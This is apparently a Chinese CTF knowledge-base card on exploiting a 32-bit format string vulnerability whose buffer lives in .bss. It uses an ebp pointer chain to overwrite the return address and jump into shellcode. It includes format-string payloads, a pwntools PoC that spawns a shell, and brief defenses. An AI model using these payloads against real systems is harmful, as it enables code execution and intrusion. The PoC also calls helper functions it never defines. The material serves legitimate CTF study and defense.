---
id: binary-pwn-format-string-nonstack-ebp-chain-bss-shellcode
title: 32 位非栈上格式化字符串：经 ebp 链两级跳板改返回地址、返回 BSS 中 shellcode
type: scenario
domain: binary
path: binary/pwn/format-string
technique: nonstack-format-string-ebp-chain-ret2bss-shellcode
aliases:
- hitcontraining_playfmt
- playfmt 格式化字符串
- ebp 链格式化字符串
- 非栈上格式化字符串改返回地址
- BSS shellcode 格式化字符串
tags:
- pwn
- format-string
- non-stack
- bss
- ebp-chain
- shellcode
- i386
- ret2shellcode
- ctf
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-13'
updated: '2026-11-14'
verification:
  verified_by: verifier-V713
  verified_at: '2026-11-14T00:21:47+08:00'
  notes: 已对照原文与13张图核对：do_fmt 循环 printf(buf) 且 buf 在 .bss(0x804a060)、checksec 无 Canary/NX/PIE 且有 RWX 段、%6$p 泄栈、%6$hhn 微调 arg10 槽指针、%10$hn 改返回地址低2字节为 0xa064 后 quit+shellcode 均与图03/04/05 及原文 exp 一致；'quit'+shellcode 从 buf+4 执行的判断与 strncmp(buf,'quit',4) 相符。未验证点：PoC 未本机复跑，stack_addr 偏移 -0x28+0x1c 为样本实测值；原文 exp 的 s=lambda data:p.send(str(data)) 对 bytes 会发送 repr，卡内 PoC 已按原始发送 bytes 修正。
---

## 一句话结论

32 位程序把输入读入 `.bss` 全局缓冲区后 `printf(buf)`，且无 Canary/NX/PIE（存在 RWX 段）时，可先 `%6$p` 泄露栈地址；用 `%6$hhn` 单字节微调第 6 个参数槽所指向的栈上指针（即第 10 个参数槽里保存的地址），使其指向当前函数的返回地址槽；再用 `%10$hn` 把返回地址低 2 字节改成 `buf+4`，最后发送 `"quit"+shellcode` 让循环退出、函数返回时直接跳入 `.bss` 中的 shellcode 获得 shell。

## 原理

- **非栈上格式串**：格式串本体在 `.bss`（本例 `buf=0x0804A060`），无法把目标地址附在输入尾部让变参槽引用；能利用的只有 `printf` 调用现场栈上现成的指针槽。
- **`%n` 的间接写语义**：`%k$hn` 把“已输出字符数”的低 16 位写到第 k 个参数槽中保存的地址处；只要参数槽里的指针可控，就能控制写落点。第 6 个参数槽（arg6）的值恰好指向另一个参数槽（arg10）本身——即 arg6 = &arg10 槽。
- **两级跳板**：先用 `%<值>c%6$hhn` 只写 1 字节，把 `[arg6]`（也就是 arg10 槽里保存的地址）的最低字节微调，使 arg10 的指针从原来的栈位置改为返回地址槽的地址；再 `%<目标低16位>c%10$hn`，通过 arg10 把返回地址低 2 字节覆写为 `buf+4`。
- **为什么只改低 2 字节**：二进制非 PIE，`.bss` 地址固定为 0x0804A064；返回地址原本是 0x080485ad 一类代码地址，其高 16 位与 0x0804 相同，因此 `%hn` 改低 2 字节即可把控制流引到 `.bss`。
- **为什么是 buf+4**：循环用 `strncmp(buf, "quit", 4)` 判断退出，输入必须以 `quit` 开头；shellcode 从 `buf+4` 开始，所以返回地址写成 `buf+4`。
- **可执行 BSS**：`checksec` 显示 `NX disabled` 且 `Has RWX segments`，`.bss` 可执行，这是 ret2shellcode 成立的前提。
- **栈地址泄露**：`%6$p` 输出保存的 ebp 值（栈地址），加固定偏移（本例 `-0x28+0x1c`）得到用于计算写入字节的栈地址。

## 触发条件

- 32 位 ELF，`printf(用户可控缓冲区)` 且缓冲区在 `.bss`/堆；无 PIE，`.bss` 地址固定。
- 无 NX（或 BSS 可执行），允许在缓冲区写 shellcode 并跳转执行。
- 栈上存在“某参数槽指向另一参数槽”的指针链（本例 arg6 → arg10 槽 → 返回地址槽），且有足够多轮输入（本例 4 轮：泄露、改指针、写返回地址、quit+shellcode）。
- 无 Canary 要求（本链不触发栈溢出，只改返回地址）。

## 利用步骤

1. 第一轮发送 `%6$p`，泄露保存的 ebp 值，按固定偏移算出栈地址。
2. 第二轮发送 `%<stack_addr低字节>c%6$hhn`，把 arg10 槽中的栈指针最低字节改成返回地址槽的地址。
3. 第三轮发送 `%<0xa064>c%10$hn`，把返回地址低 2 字节改成 `buf+4`。
4. 第四轮发送 `quit` + shellcode（`asm(shellcraft.sh())`），`strncmp` 命中退出循环，函数返回跳入 `.bss` 中 shellcode。

## PoC

```python
from pwn import *
context(arch='i386', os='linux')
p = process('./pwn')
buf = 0x0804A060

ru('==\n')
sl('%6$p')
ru('0x')
stack_addr = int(r(8), 16) - 0x28 + 0x1c          # 由 gdb 偏移确定

pl = ('%' + str(stack_addr & 0xff) + 'c%6$hhn').encode()
p.send(pl.ljust(200, b'\x00')); p.recv()

pl = ('%' + str(0xa064) + 'c%10$hn').encode()      # 返回地址 -> buf+4
p.send(pl.ljust(200, b'\x00')); p.recv()

p.send(b'quit' + asm(shellcraft.sh()))             # quit 退出循环，后续为 shellcode
p.interactive()
```

## 变体与关联

- 若目标开启 NX，可改为把返回地址改成同页后门函数或分多轮写 ROP 链（参见 `binary-pwn-format-string-stack-pointer-chain-return-address-backdoor`、`binary-pwn-format-string-limited-nonstack-loop-condition-byte-rop`）。
- 若栈上没有 arg6→arg10 这类现成指针链，可先 `%p` 泄露栈地址再用 `%hn` 造链（参见 `binary-pwn-format-string-nonstack-pointer-chain-got-overwrite`）。
- 64 位对应场景下参数槽与地址均为 8 字节，通常只能改低 2 字节并需泄露 libc/栈基址。

## 检测与防御

- 编译时开启 NX（默认）与 PIE，使 `.bss` 不可执行且地址随机化；开启 Canary 与 Full RELRO。
- 禁止 `printf(user_input)`，改用固定格式串或转义输出。
- 运行时监控 `%<大数字>c%<k>$hn`/`$hhn` 模式及超长格式化输出。
